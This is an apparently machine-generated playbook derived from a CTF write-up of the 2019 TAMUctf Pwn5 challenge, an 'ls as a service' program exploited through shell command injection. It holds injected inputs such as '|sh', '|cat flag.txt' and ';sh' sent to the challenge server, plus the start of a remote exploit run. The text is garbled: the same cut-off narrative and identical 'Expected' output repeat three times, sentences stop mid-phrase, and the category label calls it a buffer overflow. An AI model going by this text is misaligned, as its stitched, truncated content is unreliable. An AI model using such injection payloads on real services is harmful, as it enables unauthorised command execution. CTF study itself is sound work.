# Pwn5

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F21576A473E8B7CA`
> Repository: Dvd848/CTFs
> Original path: 2019_TAMUctf/Pwn5.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_TAMUctf/Pwn5.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2019 TAMUctf
**Difficulty:** 

## Description

A binary file was attached, in addition to an address and port.

## Concept

A binary file was attached, in addition to an address and port.

## Objective

Reproduce the documented solution for Pwn5 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

netcat, python, pwntools, strings, file, ghidra, radare2

## Phases

### exploitation: Solution:

Let's run the binary: This challenge looks like the previous one (Pwn4) but this time cuts our input after three characters. For example, if we enter -alt as the parameter, only -al is executed. At first I tried piping to a two-letter command: I hoped that sh would work, but it unfortunately didn't. [Update: From reading other writeups, all I needed was in fact to pass ";sh" instead of "|sh"]. Trying vi gave an interesting output but seemed to exit immediately: At last, I opened the binary in a

Documented artifact:
root@kali:/media/sf_CTFs/tamu/Pwn5# ls /bin/?? /usr/bin/?? /sbin/??
/bin/cp  /bin/ip  /bin/mt  /bin/ps  /bin/ss   /sbin/iw     /usr/bin/ar  /usr/bin/bc  /usr/bin/ex  /usr/bin/hd  /usr/bin/ld  /usr/bin/nm  /usr/bin/r2  /usr/bin/tr  /usr/bin/vi
/bin/dd  /bin/ln  /bin/mv  /bin/rm  /bin/su   /sbin/tc     /usr/bin/as  /usr/bin/cc  /usr/bin/gc  /usr/bin/id  /usr/bin/m4  /usr/bin/od  /usr/bin/ri  /usr/bin/ts  /usr/bin/wc
/bin/df  /bin/ls  /bin/nc  /bin/sh  /sbin/ip  /usr/bin/7z  /usr/bin/b2  /usr/bin/du  /usr/bin/gs  /usr/bin/js  /usr/bin/nl  /usr/bin/pr  /usr/bin/sg  /usr/bin/ul  /usr/bin/xz
root@kali:/media/sf_CTFs/tamu/Pwn5# nc pwn.tamuctf.com 4325
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|su
Result of ls |su:
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|sh
Result of ls |s

**Expected:** root@kali:/media/sf_CTFs/tamu/Pwn5# nc pwn.tamuctf.com 4325
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-al
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 19 20:46 pwn5
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|cat flag.txt
Result of ls |ca:
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-alt
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 1
...
root@kali:/media/sf_CTFs/tamu/Pwn5# strings pwn5 | grep /bin/sh
/bin/sh
...
root@kali:/media/sf_CTFs/tamu/Pwn5# python exploit.py REMOTE
[*] '/media/sf_CTFs/tamu/Pwn5/pwn5'
    Arch:     i386-32-

### exploitation: Solution: (command 2)

Let's run the binary: This challenge looks like the previous one (Pwn4) but this time cuts our input after three characters. For example, if we enter -alt as the parameter, only -al is executed. At first I tried piping to a two-letter command: I hoped that sh would work, but it unfortunately didn't. [Update: From reading other writeups, all I needed was in fact to pass ";sh" instead of "|sh"]. Trying vi gave an interesting output but seemed to exit immediately: At last, I opened the binary in a

```bash
root@kali:/media/sf_CTFs/tamu/Pwn5# nc pwn.tamuctf.com 4325
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|vi
Result of ls |vi:

~
~
~                              VIM - Vi IMproved
~
~                               version 7.4.1689
~                           by Bram Moolenaar et al.
~           Modified by pkg-vim-maintainers@lists.alioth.debian.org
~                 Vim is open source and freely distributable
~
~                        Help poor children in Uganda!
~                type  :help iccf       for information
~
~                type  :q               to exit
~                type  :help  or    for on-line help
~                type  :help version7   for version info
~
~                        Running in Vi compatible mode
~                type  :set nocp        for Vim defaults
~                type  :help cp-default for info on this
~
~
~
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
```

**Expected:** root@kali:/media/sf_CTFs/tamu/Pwn5# nc pwn.tamuctf.com 4325
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-al
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 19 20:46 pwn5
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|cat flag.txt
Result of ls |ca:
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-alt
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 1
...
root@kali:/media/sf_CTFs/tamu/Pwn5# strings pwn5 | grep /bin/sh
/bin/sh
...
root@kali:/media/sf_CTFs/tamu/Pwn5# python exploit.py REMOTE
[*] '/media/sf_CTFs/tamu/Pwn5/pwn5'
    Arch:     i386-32-

### exploitation: Solution: (command 3)

Let's run the binary: This challenge looks like the previous one (Pwn4) but this time cuts our input after three characters. For example, if we enter -alt as the parameter, only -al is executed. At first I tried piping to a two-letter command: I hoped that sh would work, but it unfortunately didn't. [Update: From reading other writeups, all I needed was in fact to pass ";sh" instead of "|sh"]. Trying vi gave an interesting output but seemed to exit immediately: At last, I opened the binary in a

```bash
root@kali:/media/sf_CTFs/tamu/Pwn5# ldd pwn5
        not a dynamic executable
root@kali:/media/sf_CTFs/tamu/Pwn5# file pwn5
pwn5: ELF 32-bit LSB executable, Intel 80386, version 1 (GNU/Linux), statically linked, for GNU/Linux 2.6.32, BuildID[sha1]=f9690a5a90e54f8336b65636e719feac16798d50, not stripped
```

**Expected:** root@kali:/media/sf_CTFs/tamu/Pwn5# nc pwn.tamuctf.com 4325
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-al
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 19 20:46 pwn5
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
|cat flag.txt
Result of ls |ca:
ls as a service (laas)(Copyright pending)
Version 2: Less secret strings and more portable!
Enter the arguments you would like to pass to ls:
-alt
Result of ls -al:
total 728
drwxr-xr-x 1 root    root      4096 Feb 19 20:47 .
drwxr-xr-x 1 root    root      4096 Mar 14 21:45 ..
-r--r--r-- 1 pwnflag pwnflag     32 Feb 19 20:46 flag.txt
-rwsr-xr-x 1 pwnflag pwnflag 730072 Feb 1
...
root@kali:/media/sf_CTFs/tamu/Pwn5# strings pwn5 | grep /bin/sh
/bin/sh
...
root@kali:/media/sf_CTFs/tamu/Pwn5# python exploit.py REMOTE
[*] '/media/sf_CTFs/tamu/Pwn5/pwn5'
    Arch:     i386-32-

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_TAMUctf/Pwn5.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_TAMUctf/Pwn5.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
